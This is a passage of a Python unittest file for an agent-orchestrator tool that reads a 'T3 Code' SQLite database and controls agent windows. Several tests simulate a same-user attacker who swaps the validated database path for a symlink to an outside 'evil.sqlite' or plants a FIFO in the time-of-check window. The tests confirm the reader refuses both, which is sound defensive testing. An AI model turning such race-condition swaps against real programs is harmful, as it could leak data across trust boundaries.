        fd = ac.open_t3_db_fd(good, self.base)
        self.assertIsInstance(fd, int)
        os.close(fd)

    def test_swap_to_a_file_outside_the_root_is_refused(self):
        """The descriptor, not the name, decides containment.

        A same-uid attacker replaces the validated path with a symlink to a DB
        outside the trust root between the check and the open. Because every
        check runs on the opened descriptor, the planted target is judged where
        it really lives and refused — the read never leaves the root.
        """
        legit = os.path.join(self.base, "statev2.sqlite")
        conn = _create_t3_db(legit)
        conn.close()
        os.chmod(legit, 0o600)

        outside_dir = tempfile.mkdtemp(prefix="t3-outside-", dir="/tmp")
        self.addCleanup(shutil.rmtree, outside_dir, True)
        os.chmod(outside_dir, 0o700)
        outside = os.path.join(outside_dir, "evil.sqlite")
        conn = _create_t3_db(outside)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "evil", "/home/alberto/repo/evil"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-evil", "p1", "LEAKED-TITLE", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-evil", "t-evil", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        conn.close()
        os.chmod(outside, 0o600)

        real_open = ac.os.open
        swapped = []

        def swap_then_open(path, *args, **kwargs):
            if os.path.basename(str(path)) == "statev2.sqlite" and not swapped:
                os.unlink(path)
                os.symlink(outside, path)  # name now points outside the root
                swapped.append(True)
            return real_open(path, *args, **kwargs)

        with mock.patch.object(ac.os, "open", side_effect=swap_then_open):
            ok, cards = ac.read_t3_agents(db_path=legit, now=self.now, trust_root=self.base)

        self.assertTrue(swapped, "the swap never ran; the test proves nothing")
        self.assertFalse(ok, "a DB outside the trust root must be refused")
        self.assertEqual(cards, [])

    def test_fifo_planted_in_the_swap_window_does_not_wedge(self):
        """A FIFO arriving AFTER validation must be refused, not blocked on.

        This is the hazard the pre-existing FIFO test cannot see: there the FIFO
        is in place before validation. Here it arrives between the validation and
        the open, which is exactly what O_NONBLOCK|O_NOFOLLOW guards.
        """
        legit = os.path.join(self.base, "statev2.sqlite")
        conn = _create_t3_db(legit)
        conn.close()
        os.chmod(legit, 0o600)
        fifo = os.path.join(self.base, "trap.sqlite")
        os.mkfifo(fifo)

        real_open = ac.os.open
        planted = []

        def swap_then_open(path, *args, **kwargs):
            if os.path.basename(str(path)) == "statev2.sqlite" and not planted:
                os.replace(fifo, path)
                planted.append(True)
            return real_open(path, *args, **kwargs)

        observed = []
        with mock.patch.object(ac.os, "open", side_effect=swap_then_open):
            worker = threading.Thread(
                target=lambda: observed.append(
                    ac.read_t3_agents(db_path=legit, now=self.now, trust_root=self.base)
                ),
                daemon=True,
            )
            worker.start()
            worker.join(3.0)
        self.assertFalse(worker.is_alive(), "a FIFO planted in the swap window wedged the reader")
        self.assertEqual(observed, [(False, [])])

    def test_row_payload_is_bounded_before_json_parse(self):
        """One huge payload_json row must not be materialised in full."""
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-big", "p1", "Big row", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-big", "t-big", 1, "claude", "completed", _iso(self.now - 60), _iso(self.now - 5), "{}"),
        )
        huge = "x" * (ac.T3_MAX_ROW_BYTES * 4)
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-big", "t-big", "r-big", 1, "assistant_message", "completed", _iso(self.now - 5),
             json.dumps({"text": huge})),
        )
        conn.commit()
        conn.close()

        # Read the row the way the collector does and assert the cap held.
        conn = sqlite3.connect(self.db_path)
        self.addCleanup(conn.close)
        cur = conn.cursor()
        row = cur.execute(
            "SELECT substr(payload_json, 1, %d) AS payload_json "
            "FROM orchestration_v2_projection_turn_items LIMIT 1;" % ac.T3_MAX_ROW_BYTES
        ).fetchone()
        self.assertLessEqual(len(row[0]), ac.T3_MAX_ROW_BYTES)

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        # Truncated JSON fails to parse, so the summary falls back cleanly.
        done = [c for c in cards if c["pane_id"] == "t3:t-big"]
        self.assertEqual(len(done), 1)
        self.assertEqual(done[0]["status"], "completed")
        self.assertLessEqual(len(done[0]["detail"]), 120)


class TestT3ProcessAndControl(unittest.TestCase):
    def test_process_classification(self):
        self.assertTrue(ac.is_t3_process("/tmp/.mount_T3-Codmccdai/t3code"))
        self.assertTrue(ac.is_t3_server_process("/tmp/.mount_T3-Codmccdai/t3code"))
        self.assertTrue(ac.is_t3_server_process("/home/alberto/.local/share/t3code/T3-Code.AppImage"))
        self.assertTrue(ac.is_t3_server_process(
            "/tmp/.mount_T3-Codmccdai/t3code --require /tmp/.mount_T3-Codmccdai/resources/app.asar/apps/desktop/dist-electron/compileCache.cjs "
            "/tmp/.mount_T3-Codmccdai/resources/app.asar/apps/server/dist/bin.mjs --bootstrap-fd 3"
        ))
        self.assertTrue(ac.is_t3_process("/tmp/.mount_T3-Codmccdai/t3code /tmp/.mount_T3-Codmccdai/resources/app.asar/apps/server/dist/process-launcher.mjs"))
        self.assertFalse(ac.is_t3_server_process("/tmp/.mount_T3-Codmccdai/t3code /tmp/.mount_T3-Codmccdai/resources/app.asar/apps/server/dist/process-launcher.mjs"))
        self.assertFalse(ac.is_t3_server_process("/tmp/.mount_T3-Codmccdai/t3code --type=renderer"))
        self.assertFalse(ac.is_t3_server_process("/tmp/.mount_T3-Codmccdai/t3code /tmp/.mount_T3-Codmccdai/resources/app.asar/apps/server/dist/bin.mjs acp-mcp-bridge"))
        self.assertFalse(ac.is_t3_process("/usr/bin/ghostty -e agy"))

    def test_t3_children_deduped_against_t3_cards_in_standalone_scan(self):
        t3_main = {"pid": 100, "ppid": 1, "cmd": "/tmp/.mount_T3-Codmccdai/t3code", "argv": ["/tmp/.mount_T3-Codmccdai/t3code"], "cwd": "/home/alberto", "state": "S"}
        t3_launcher = {"pid": 101, "ppid": 100, "cmd": "/tmp/.mount_T3-Codmccdai/t3code /tmp/.mount_T3-Codmccdai/resources/app.asar/apps/server/dist/process-launcher.mjs", "argv": ["/tmp/.mount_T3-Codmccdai/t3code"], "cwd": "/home/alberto", "state": "S"}
        t3_agy = {"pid": 102, "ppid": 101, "cmd": "/home/alberto/.local/bin/agy acp", "argv": ["/home/alberto/.local/bin/agy", "acp"], "cwd": "/home/alberto/repo/agent-orchestr", "state": "S"}
        ghostty = {"pid": 200, "ppid": 1, "cmd": "/usr/bin/ghostty", "argv": ["/usr/bin/ghostty"], "cwd": "/home/alberto", "state": "S"}
        term_claude = {"pid": 201, "ppid": 200, "cmd": "/usr/bin/claude", "argv": ["/usr/bin/claude"], "cwd": "/home/alberto/repo/other", "state": "S"}
        procs = {100: t3_main, 101: t3_launcher, 102: t3_agy, 200: ghostty, 201: term_claude}

        def ancestors(pid):
            out = []
            cur = procs[int(pid)]["ppid"]
            while cur in procs:
                out.append(procs[cur])
                cur = procs[cur]["ppid"]
            return out

        clients = [
            {"address": "0x111", "class": "com.t3tools.T3Code", "pid": 100, "workspace": {"id": 2, "name": "2"}, "title": "T3 Code"},
            {"address": "0x222", "class": "com.mitchellh.ghostty", "pid": 200, "workspace": {"id": 1, "name": "1"}, "title": "Ghostty"},
        ]

        t3_card = {
            "pane_id": "t3:thread-1", "pid": 100, "origin": "t3", "origin_label": "T3 Code",
            "agent": "agy", "agent_display": "Agy", "status": "working", "title": "Fix bug",
            "detail": "Running tests", "cwd": "~/repo/agent-orchestr", "repo": "agent-orchestr",
            "workspace": "Desktop 2", "tab": "main", "pane_label": "", "focused": False,
            "model": "gemini-4-neon", "session_path": "", "has_question": False,
            "can_focus": True, "can_control": False,
        }

        with mock.patch.object(ac.glob, "glob", side_effect=lambda pat: [f"/proc/{p}" for p in procs] if pat == "/proc/[0-9]*" else []), \
             mock.patch.object(ac, "get_process_info", side_effect=lambda pid: procs[int(pid)]), \
             mock.patch.object(ac, "get_process_ancestors", side_effect=ancestors), \
             mock.patch.object(ac, "get_hypr_clients", return_value=clients), \
             mock.patch.object(ac, "read_claude_hook_status", return_value=None), \
             mock.patch.object(ac, "find_session_for_process", return_value=None), \
             mock.patch.object(ac, "read_t3_agents", return_value=(True, [t3_card])):
            rows = ac.scan_standalone_agents([], set(), set())

        # The terminal card now carries its own process identity (pid + start
        # time) so Stop can never fall back to the shared Ghostty window.
        self.assertRegex(rows[0]["pane_id"], r"^terminal:session:201:\d+:0x222$")
        self.assertEqual(rows[0]["pid"], 201)
        self.assertEqual([r["pane_id"] for r in rows[1:]], ["t3:thread-1"])
        self.assertEqual(rows[1]["status"], "working")

    def test_fallback_t3_cards_are_not_killable_or_duplicated(self):
        """When the T3 DB is unreadable, T3 agents must not become killable cards.

        The old fallback re-emitted them as 'terminal' cards carrying the T3
        window's address, so one ✕ killed every agent under T3 and closed the
        app, and two agents in one window collided on pane_id.
        """
        t3_main = {"pid": 100, "ppid": 1, "cmd": "/tmp/.mount_T3-Codmccdai/t3code",
                   "argv": ["/tmp/.mount_T3-Codmccdai/t3code"], "cwd": "/home/alberto", "state": "S"}
        t3_launcher = {"pid": 101, "ppid": 100,
                       "cmd": "/tmp/.mount_T3-Codmccdai/t3code /tmp/.mount_T3-Codmccdai/resources/app.asar/apps/server/dist/bin.mjs",
                       "argv": ["/tmp/.mount_T3-Codmccdai/t3code"], "cwd": "/home/alberto", "state": "S"}
        agy = {"pid": 102, "ppid": 101, "cmd": "/home/alberto/.local/bin/agy acp",
               "argv": ["/home/alberto/.local/bin/agy", "acp"], "cwd": "/home/alberto/repo/a", "state": "S"}
        claude = {"pid": 103, "ppid": 101, "cmd": "/home/alberto/.local/bin/claude",
                  "argv": ["/home/alberto/.local/bin/claude"], "cwd": "/home/alberto/repo/b", "state": "S"}
        procs = {100: t3_main, 101: t3_launcher, 102: agy, 103: claude}

        def ancestors(pid):
            out, cur = [], procs[int(pid)]["ppid"]
            while cur in procs:
                out.append(procs[cur])
                cur = procs[cur]["ppid"]
            return out

        clients = [{"address": "0x111", "class": "com.t3tools.T3Code", "pid": 100,
                    "workspace": {"id": 2, "name": "2"}, "title": "T3 Code"}]

        with mock.patch.object(ac.glob, "glob", side_effect=lambda pat: [f"/proc/{p}" for p in procs] if pat == "/proc/[0-9]*" else []), \
             mock.patch.object(ac, "get_process_info", side_effect=lambda pid: procs[int(pid)]), \
             mock.patch.object(ac, "get_process_ancestors", side_effect=ancestors), \
             mock.patch.object(ac, "get_hypr_clients", return_value=clients), \
             mock.patch.object(ac, "read_claude_hook_status", return_value=None), \
             mock.patch.object(ac, "find_session_for_process", return_value=None), \
             mock.patch.object(ac, "read_t3_agents", return_value=(False, [])):
            rows = ac.scan_standalone_agents([], set(), set())

        t3_rows = [r for r in rows if r["origin"] == "t3"]
        self.assertEqual(len(t3_rows), 2, rows)
        self.assertEqual(len({r["pane_id"] for r in t3_rows}), 2, "fallback cards collided on pane_id")
        for r in t3_rows:
            self.assertFalse(r.get("can_focus", True), r)
            self.assertFalse(r.get("can_control", True), r)
            self.assertTrue(r["pane_id"].startswith("t3:"), r["pane_id"])
        # Nothing may be addressed as the T3 window itself (the old kill vector).
        self.assertFalse(any(r["pane_id"] == "terminal:addr:0x111" for r in rows), rows)

    def test_focus_and_kill_contract_for_t3_targets(self):
        clients = [
            {"address": "0x555ea1d4bd60", "class": "com.t3tools.T3Code", "title": "T3 Code", "workspace": {"id": 2}},
        ]
        with mock.patch.object(ac, "get_hypr_clients", return_value=clients), \
             mock.patch.object(ac, "focus_hypr_window") as focus_mock:
            res = ac.focus_pane("t3:37ed561f")
        self.assertTrue(res["ok"])
        focus_mock.assert_called_once_with(clients[0])

        with mock.patch.object(ac, "close_hypr_window") as close_mock, \
             mock.patch.object(ac.os, "kill") as kill_mock:
            res = ac.kill_target("t3:37ed561f")
        self.assertFalse(res["ok"])
        self.assertIn("managed inside T3 Code", res["error"])
        close_mock.assert_not_called()
        kill_mock.assert_not_called()

    def test_focus_handles_null_workspace_and_reports_focus_failure(self):
        """Hyprland reports 'workspace': null; that must not raise."""
        clients = [{"address": "0xabc", "class": "com.t3tools.T3Code", "title": "T3 Code", "workspace": None}]
        with mock.patch.object(ac, "get_hypr_clients", return_value=clients), \
             mock.patch.object(ac, "focus_hypr_window", return_value=True):
            res = ac.focus_pane("t3:thread-1")
        self.assertTrue(res["ok"])
        self.assertIsNone(res["workspace"])

        with mock.patch.object(ac, "get_hypr_clients", return_value=clients), \
             mock.patch.object(ac, "focus_hypr_window", return_value=False):
            res = ac.focus_pane("t3:thread-1")
        self.assertFalse(res["ok"], "a failed focus dispatch must not report ok")

    def test_window_lookup_ignores_a_matching_title_on_another_app(self):
        """A browser on 'T3 Code documentation' is not the T3 window."""
        browser = {"address": "0xb00", "class": "firefox", "initialClass": "firefox",
                   "initialTitle": "T3 Code documentation", "title": "T3 Code documentation"}
        real = {"address": "0xb01", "class": "com.t3tools.T3Code", "initialClass": "com.t3tools.T3Code",
                "initialTitle": "T3 Code", "title": "agent-orchestr"}
        self.assertEqual(ac.find_t3_hypr_window([browser, real])["address"], "0xb01")
        self.assertIsNone(ac.find_t3_hypr_window([browser]))


if __name__ == "__main__":
    unittest.main(verbosity=2)
